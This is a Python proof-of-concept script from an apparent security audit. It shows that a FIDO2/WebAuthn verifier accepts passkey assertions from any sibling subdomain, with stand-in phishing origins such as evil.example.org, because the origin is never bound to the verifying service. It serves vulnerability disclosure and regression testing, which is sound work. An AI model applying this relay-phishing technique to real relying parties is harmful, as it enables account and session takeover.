#!/usr/bin/env python3
"""
F-03 (HIGH) — `webauthn-fido2`: `clientData.origin` is only suffix-matched against `rp_id`; it is never
bound to the relying party that is actually verifying (`service_id` for auth-challenge / auth-upgrade,
the executor for invocation / session-open, the local host for owner-command / statement).

Where
-----
* SPEC-01 §4.1 "Strict `origin` validation" rule (b): `<ascii-host>` equals `rp_id` **or ends with
  "." + rp_id**  (spec/SPEC-01-wire-and-crypto.md:88).
* tools/seallink_ref.py:1275-1305 `_fido2_origin_matches_rp_id` — `return host == rp_id or host.endswith("." + rp_id)`.
* tools/seallink_verifier.py:3011-3019 (auth-challenge) and :3160-3168 (auth-upgrade) only compare
  `rp_id` with `service_id` (`_rp_id_matches_service`, :270-296) — the *origin* is never compared with
  `service_id`.
* tools/seallink_verifier.py:8834-8872 (`_verify_named_recipient_auth`), :8930-8941, :3285-3343,
  :8582-8623 — invocation / owner-command / statement: no origin or `expected_rp_id` binding at all.
* The only origin knob, `allowed_fido2_origins` (verifier.py:1301/1335), is an *additional allow-list*
  (ref.py:1282), it cannot restrict.

Why it matters
--------------
WebAuthn's phishing resistance is exactly: "the RP verifies that clientData.origin is the RP's own
origin" (WebAuthn L2 §7.2 step 13). A browser lets ANY origin whose registrable domain matches use
`rpId = example.org`, so `https://evil.example.org` (sibling sub-domain: user content host, forgotten
CNAME / sub-domain takeover, XSS on any sibling app) can run a normal-looking passkey prompt with
`challenge = signing_digest(<any SealLink object>)`. The authenticator signs an opaque 32-byte
challenge, so:

  A. the page relays a `seallink-auth-challenge/1` of the real service `sso.example.org`
     -> the real service ADMITs the session (relay phishing, even with `expected_rp_id` configured);
  B. the page asks for a signature over a `seallink-invocation/1` digest
     -> an unrelated executor ADMITs an invocation of a grant addressed to the victim's name.

Both ADMIT below. Control cases show an unrelated origin is refused, i.e. the origin check exists but
is anchored to the wrong thing.

Exit code 0 == vulnerability reproduced.
"""

from __future__ import annotations

import copy
import json

from _common import Report, load_case, run_case, sl

R = Report("F-03  FIDO2 clientData.origin is not bound to service_id / executor (sibling-origin relay + blind-signing oracle)")

p256_sk = sl.deterministic_p256_privkey("d16-fido2-p256")  # the victim's passkey (fixture key of the published vectors)


def origin_of(env: dict) -> str:
    return json.loads(bytes.fromhex(env["signatures"]["sigs"][0]["client_data_hex"]))["origin"]


# ----------------------------------------------------------------------------------------------------
R.section("A. seallink-auth-challenge/1 for service_id = sso.example.org, AuthEntry rp_id = example.org (presence uv)")
base = load_case("d16-b02-fido2-ed1-valid-cbor-map-admit")
payload = base["inputs"]["challenge"]["payload"]
R.info(f"service_id={payload['service_id']!r} rp_id={payload['rp_id']!r} name={payload['name']!r}")
R.check("published baseline case -> ADMIT", run_case(copy.deepcopy(base)) == ("ADMIT", None))


def auth_case(origin: str, **extra: object) -> tuple[str, str | None]:
    c = copy.deepcopy(base)
    c["inputs"]["challenge"] = sl.sign_envelope(
        payload, [p256_sk], alg="fido2-es256", rp_id="example.org", origin=origin, fido2_flags=0x05
    )
    assert origin_of(c["inputs"]["challenge"]) == origin
    c["inputs"].update(extra)
    return run_case(c)


res = auth_case("https://evil.example.org")
R.check("assertion collected on https://evil.example.org -> ADMIT at sso.example.org", res == ("ADMIT", None), str(res))
res = auth_case("https://evil.example.org", expected_rp_id="example.org")
R.check("... still ADMIT with expected_rp_id='example.org' configured", res == ("ADMIT", None), str(res))
res = auth_case("https://attacker-controlled.user-content.example.org:8443")
R.check("deep sub-domain + arbitrary port -> ADMIT", res == ("ADMIT", None), str(res))
res = auth_case("https://evil.org")
R.check("control: unrelated origin https://evil.org -> REFUSE WIRE_SIGNATURE", res == ("REFUSE", "WIRE_SIGNATURE"), str(res))

# ----------------------------------------------------------------------------------------------------
R.section("B. seallink-invocation/1 by a named recipient (sets.auth fido2-es256, rp_id = seallink.local) at executor id/station-a")
inv_base = load_case("d16-q5-contract-bound-name-recipient-fido2-uv-admit")
inv_payload = inv_base["inputs"]["invocation"]["payload"]
R.info(f"executor={inv_payload['executor']['name']!r} action={inv_payload['action']!r} "
       f"policy.rp_id={inv_base['inputs']['invocation']['signatures']['policy']['rp_id']!r}")
R.check("published baseline case -> ADMIT", run_case(copy.deepcopy(inv_base)) == ("ADMIT", None))


def inv_case(origin: str) -> tuple[str, str | None]:
    c = copy.deepcopy(inv_base)
    c["inputs"]["invocation"] = sl.sign_envelope(
        inv_payload, [p256_sk], alg="fido2-es256", rp_id="seallink.local", origin=origin, fido2_flags=0x05
    )
    return run_case(c)


res = inv_case("https://login-phish.seallink.local")
R.check("passkey prompt shown by https://login-phish.seallink.local -> executor id/station-a ADMITs the invocation",
        res == ("ADMIT", None), str(res))
res = inv_case("https://evil.org")
R.check("control: unrelated origin -> REFUSE WIRE_SIGNATURE", res == ("REFUSE", "WIRE_SIGNATURE"), str(res))
R.info("Nothing in the verified data ties the assertion to executor 'id/station-a': the executor has no origin,")
R.info("no expected_rp_id, and the WebAuthn challenge is the opaque 32-byte signing_digest (SPEC-01 §8 'No blind digest signing').")

R.finish(
    "EXPLOIT CONFIRMED — any web origin under rp_id yields assertions accepted by an unrelated verifier.",
    "NOT REPRODUCED — origin is now bound to the verifying party (already fixed?).",
)
